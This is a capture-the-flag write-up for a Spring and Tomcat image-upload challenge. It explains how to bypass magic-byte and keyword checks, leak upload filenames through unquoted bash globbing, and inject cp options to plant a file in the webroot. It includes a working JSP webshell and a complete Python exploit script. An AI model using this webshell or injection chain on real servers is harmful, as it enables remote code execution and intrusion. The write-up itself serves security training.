## Resizing Area  

<img src="images/chall.png" width=600>

This challenge involves a Spring application served with Apache Tomcat that allows us to upload images.  

The Dockerfile shows that `flag.c` is added to root and is compiled to produce the `/flag` binary, whose perms only allow it to be executed.  

This hints that we are meant to get RCE to execute `/flag` somehow.  

```dockerfile
## Add FLAG
COPY ./deploy/flag.c /flag.c
RUN gcc /flag.c -o /flag \
    && chmod 111 /flag && rm /flag.c
```

Files are configured to be served from the `/uploads/` endpoint.  

```java
@Configuration
public class WebConfig implements WebMvcConfigurer {
    private static final Logger logger = LoggerFactory.getLogger(WebConfig.class);

    @Value("${file.upload-dir}")
    private String uploadDir;

    @Bean
    public InternalResourceViewResolver viewResolver() {
        InternalResourceViewResolver resolver = new InternalResourceViewResolver();
        resolver.setPrefix("/WEB-INF/views/");
        resolver.setSuffix(".jsp");
        return resolver;
    }

    @Override
    public void addResourceHandlers(ResourceHandlerRegistry registry) {
        String currentDir = System.getProperty("user.dir");
        String absoluteUploadPath = "file:" + currentDir + "/" + uploadDir + "/";
        logger.info("Serving files from: " + absoluteUploadPath);
        registry.addResourceHandler("/uploads/**").addResourceLocations(absoluteUploadPath);
    }

}
```

The root endpoint's `POST` handler allows us to sign a JWT token with an arbitrary name. This will come in handy later on.  

```java
@Controller
@RequestMapping("/")
public class IndexController {

    private final JwtUtil jwtUtil;

    @Autowired
    public IndexController(JwtUtil jwtUtil) {
        this.jwtUtil = jwtUtil;
    }

    @GetMapping("/")
    public String showForm() {
        return "index";
    }

    @PostMapping("/")
    public String addName(@RequestParam String name, HttpServletResponse response, RedirectAttributes redirectAttributes) {
        String jwt = jwtUtil.generateToken(name);
        Cookie jwtCookie = new Cookie("Authorization", jwt);
        jwtCookie.setHttpOnly(true);
        jwtCookie.setPath("/");
        response.addCookie(jwtCookie);
        return "redirect:/image/upload";
    }
}
```

The image upload functionality in `/image/upload` is rather interesting. There are a bunch of checks that attempt to restrict the uploaded file to only JPGs and PNGs.  

Furthermore, once the image is uploaded, the server changes the filename to a randomly generated SHA256 salt, meaning we can't normally access our file afterwards.  

```java
@Controller
@RequestMapping("/image")
public class ImageUploadController {

    ...

    @PostMapping("/upload")
    public String doFileUpload(@RequestParam("file") MultipartFile file, RedirectAttributes redirectAttributes) {
        if (file.isEmpty()) {
            redirectAttributes.addFlashAttribute("message", "File is empty");
            return "redirect:/image/upload";
        }
        String fileName = file.getOriginalFilename();
        if (fileName != null) {
            if (!fileName.matches("^[a-zA-Z0-9_.-]+$")) {
                redirectAttributes.addFlashAttribute("message", "Invalid file name");
                return "redirect:/image/upload";
            }
            String fileExtension = fileName.substring(fileName.lastIndexOf(".") + 1).toLowerCase();
            if (!fileExtension.equals("jpg") && !fileExtension.equals("jpeg") && !fileExtension.equals("png")) {
                redirectAttributes.addFlashAttribute("message", "Invalid file extension");
                return "redirect:/image/upload";
            }
            if (!imageValidService.isValidImage(file)) {
                redirectAttributes.addFlashAttribute("message", "Invalid image format");
                return "redirect:/image/upload";
            }

        } else {
            redirectAttributes.addFlashAttribute("message", "File is empty");
            return "redirect:/image/upload";
        }

        try {
            // ** Add SHA256 for security **
            String name = fileName.substring(0, fileName.lastIndexOf('.'));
            String ext = fileName.substring(fileName.lastIndexOf('.'));
            String secret = generateSalt();
            String hashedName = SHA256(name, secret);
            Path path = Paths.get(uploadDir, hashedName + ext);
            file.transferTo(path.toFile());
            redirectAttributes.addFlashAttribute("filename", file.getOriginalFilename());
            return "redirect:/image/resize";
        } catch (IOException | NoSuchAlgorithmException e) {
            e.printStackTrace();
            redirectAttributes.addFlashAttribute("message", "File upload failed");
            return "redirect:/image/upload";
        }
    }
}
```

The `isValidImage()` check is also rather interesting.  

It does a loose check of the uploaded file's MIME type using pre-defined JPG and PNG signatures, and also uses a simple filter that blocks `Runtime`, `File` and `exec` to prevent users from uploading a webshell.  

Clearly, this implies that we are meant to upload a webshell to gain RCE and execute `/flag`.  

```java
@Service
public class ImageValidService {

    private static final byte[] JPEG_SIGNATURE = new byte[]{(byte) 0xFF, (byte) 0xD8, (byte) 0xFF};
    private static final byte[] PNG_SIGNATURE = new byte[]{(byte) 0x89, (byte) 0x50, (byte) 0x4E, (byte) 0x47};

    private boolean isJpegHeader(byte[] header) {
        if (header.length < JPEG_SIGNATURE.length) {
            return false;
        }
        for (int i = 0; i < JPEG_SIGNATURE.length; i++) {
            if (header[i] != JPEG_SIGNATURE[i]) {
                return false;
            }
        }
        return true;
    }

    private boolean isPngHeader(byte[] header) {
        if (header.length < PNG_SIGNATURE.length) {
            return false;
        }
        for (int i = 0; i < PNG_SIGNATURE.length; i++) {
            if (header[i] != PNG_SIGNATURE[i]) {
                return false;
            }
        }
        return true;

    }

    public boolean isValidImage(MultipartFile file) {
        try (InputStream is = file.getInputStream()) {
            byte[] header = new byte[8];
            is.read(header, 0, header.length);
            if (isPngHeader(header) || isJpegHeader(header)) {

                byte[] fileBytes = is.readAllBytes();
                String fileContent = new String(fileBytes, StandardCharsets.UTF_8);
            
                // Preventing Web Shell
                if (fileContent.contains("Runtime") ||
                    fileContent.contains("File") || 
                    fileContent.contains("exec")) {
                    return false;
                }

                return true;
            }
        } catch (IOException e) {
            e.printStackTrace();
        }
        return false;
    }

}
```

We can craft a simple JSP webshell that avoids the aforementioned restricted keywords, then prepend the PNG magic bytes, allowing us to upload a webshell into the server.  

```python
webshell = '''
<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        ProcessBuilder pb = new ProcessBuilder("/bin/sh", "-c", cmd);
        pb.redirectErrorStream(true);
        
        Process p = pb.start();
        InputStream in = p.getInputStream();
        
        byte[] buf = new byte[4096];
        int n;
        
        while ((n = in.read(buf)) != -1) {
            out.write(new String(buf, 0, n));
        }
    }
%>
'''

payload = bytes([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]) + webshell.encode()

res = s.post(f"{url}/image/upload", files={
    "file": ("payload.png", payload, "image/png")
})
```

However, just uploading the webshell alone isn't enough. The filename is replaced with the randomised salt, and even if we knew the salt, we need the file to have a `.jsp` extension, in order for Tomcat to correctly server it as a JSP file to give us RCE.  

Luckily, the functionality in `/api/test` can help us achieve that.  

`/api/test/check` runs a `/tmp/check.sh` script that tests the username we used to sign our current JWT token, and displays the username and the HTTP status.  

```java
@Controller
@RequestMapping("/api/test")
public class TestApi {
    private final JwtUtil jwtUtil;

    public TestApi(JwtUtil jwtUtil) {
        this.jwtUtil = jwtUtil;
    }

    @GetMapping("/u")
    public ResponseEntity<Map<String, String>> doTest() {
        Map<String, String> response = new HashMap<>();
        response.put("result", "success");
        response.put("message", "OK");
        return ResponseEntity.ok(response);
    }

    @GetMapping("/check")
    public ResponseEntity<Map<String, String>> doCheck(HttpServletRequest request) {
        Map<String, String> response = new HashMap<>();
        String jwt = null;
        String name = null;
        for (Cookie cookie : request.getCookies()) {
            if ("Authorization".equals(cookie.getName())) {
                jwt = cookie.getValue();
            }
        }
        name = jwtUtil.getUsernameFromToken(jwt);
        if (!name.matches("^[a-zA-Z0-9_.!@%^*/]+$")) {
            response.put("result", "fail");
            response.put("message", "Invalid name");
            return ResponseEntity.status(400).body(response);
        }
        String cmd = "/tmp/check.sh" + " " + name;
        try {
            Process p = Runtime.getRuntime().exec(cmd);
            BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line = null;
            StringBuilder sb = new StringBuilder();
            while ((line = reader.readLine()) != null) {
                sb.append(line).append('\n');
            }
            p.waitFor();
            response.put("result", "success");
            response.put("message", sb.toString());
        } catch (IOException | InterruptedException e) {
            throw new RuntimeException(e);
        }
        return ResponseEntity.ok(response);
    }

}
```

In `check.sh`, `$name` is unquoted. If we were to pass a directory with a wildcard into `$name`, Bash will glob-expand it, exposing all the uploaded filenames in `/uploads`, allowing us to discover the real on-disk filename of our uploaded webshell payload.  

```bash
#!/bin/bash

name=$1
echo "name: " $name

url="http://localhost:8080/api/test/u"
response=$(curl -o /dev/null -s -w "%{http_code}" $url)

echo "Status code from $url: " $response
```

Using the default Tomcat directory layout, we can derive the full filepath of the uploads directory as `/usr/local/tomcat/uploads`.  

After using that directory path to sign a JWT token, we just have to visit `/api/test/check` to leak the filename of our payload.  

```python
UPLOAD_DIR = "/usr/local/tomcat/uploads"

res = s.post(url, data={
    'name': f'{UPLOAD_DIR}/*'
})

res = s.get(f'{url}/api/test/check')

payload_path = re.findall(r'/([0-9a-z]+\.png)', res.text)[-1]
```

Now, the last remaining step is to figure out how to change the extension of our payload from `.png` to `.jsp`.  

In the `/api/image/resize` endpoint, we can spot a huge vulnerability in the image resize functionality. The server takes a user-supplied `filename` field, which it directly interpolates into a `/bin/cp` call without proper sanitisation, giving us a command injection vector.  

```java
@Controller
@RequestMapping("/api/image")
public class ImageApi {

    ...

    @PostMapping("resize")
    public ResponseEntity<Map<String, Object>> doResize(
            @RequestParam("filename") String filename,
            @RequestParam("width") int width,
            @RequestParam("height") int height) throws IOException {

        Map<String, Object> response = new HashMap<>();

        String cmd = "/bin/cp" + " " + uploadDir + "/" + filename + " " + "/tmp";
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(cmd);
            p.waitFor();
        } catch (InterruptedException e) {
            throw new RuntimeException("Error: " + e.getMessage());

        }

        if ((width <= 0 || width >= 1024) || (height <= 0) || height >= 1024) {
            response.put("result", "fail");
            response.put("message", "Out of range");
            response.put("downloadUrl", null);
            return ResponseEntity.status(500).body(response);
        }

        File file = new File(uploadDir + "/" + filename);

        try {
            BufferedImage originalImage = ImageIO.read(file);
            Image resizedImage = originalImage.getScaledInstance(width, height, Image.SCALE_SMOOTH);

            BufferedImage newImage = new BufferedImage(width, height, BufferedImage.TYPE_INT_ARGB);
            Graphics2D g2d = newImage.createGraphics();
            g2d.drawImage(resizedImage, 0, 0, null);
            g2d.dispose();

            File outputFile = new File("/tmp" + "/" + "resized_" + file.getName());
            ImageIO.write(newImage, file.getName().substring(file.getName().lastIndexOf('.') + 1), outputFile);
            response.put("result", "success");
            response.put("message", "Image resized successfully");
            // ** TODO: Add SHA256 **
            response.put("downloadUrl", "/api/image/download?filename=resized_" + file.getName());
            return ResponseEntity.ok(response);

        } catch (IOException e) {
            response.put("result", "error");
            response.put("message", "Error resizing the image.");
            response.put("downloadUrl", null);

            return ResponseEntity.status(500).body(response);
        }

    }

    ...
```

Using this command injection vector, we can transform the `cp` call as shown below.  

We inject `-T` to get `cp` to rename the file to `shell.jsp` and copy it into the webroot instead, then use `-S` to treat `/tmp` as a backup suffix and effectively negate it from the overall command.  

```bash
/bin/cp /usr/local/tomcat/uploads/<uploaded payload filename> -T /usr/local/tomcat/webapps/ROOT/shell.jsp -S /tmp
```

Now that everything is setup, we just have to visit `/shell.jsp` to execute `/flag`.  

Below is my full solve script for this challenge.  

```python
import requests
import re

url = "http://host3.dreamhack.games:12110/"
s = requests.Session()

# login
res = s.post(url, data={
    'name': 'hacked'
})

print("> Logged in")

# upload webshell
webshell = '''
<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        ProcessBuilder pb = new ProcessBuilder("/bin/sh", "-c", cmd);
        pb.redirectErrorStream(true);
        
        Process p = pb.start();
        InputStream in = p.getInputStream();
        
        byte[] buf = new byte[4096];
        int n;
        
        while ((n = in.read(buf)) != -1) {
            out.write(new String(buf, 0, n));
        }
    }
%>
'''

payload = bytes([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]) + webshell.encode()

res = s.post(f"{url}/image/upload", files={
    "file": ("payload.png", payload, "image/png")
})

assert res.status_code == 200
print("> Uploaded webshell")

# leak saved filename
UPLOAD_DIR = "/usr/local/tomcat/uploads"

res = s.post(url, data={
    'name': f'{UPLOAD_DIR}/*'
})

res = s.get(f'{url}/api/test/check')

payload_path = re.findall(r'/([0-9a-z]+\.png)', res.text)[-1]

print("> Found payload path:", payload_path)

# write webshell to root
webshell_path = 'shell.jsp'

payload = f"{payload_path} -T /usr/local/tomcat/webapps/ROOT/{webshell_path} -S"

res = s.post(f"{url}/api/image/resize", data={
    "filename": payload, 
    "width": "1", 
    "height": "1"
})

# rce
res = s.get(f"{url}/{webshell_path}", params={
    "cmd": "/flag"
})

flag = re.findall(r'DH{.+}', res.text)[0].strip()
print("Flag:", flag)
```

Flag: `DH{b00699709fcce4947dfb872750de587357f3d6f1790db809ecf89307b0294605}`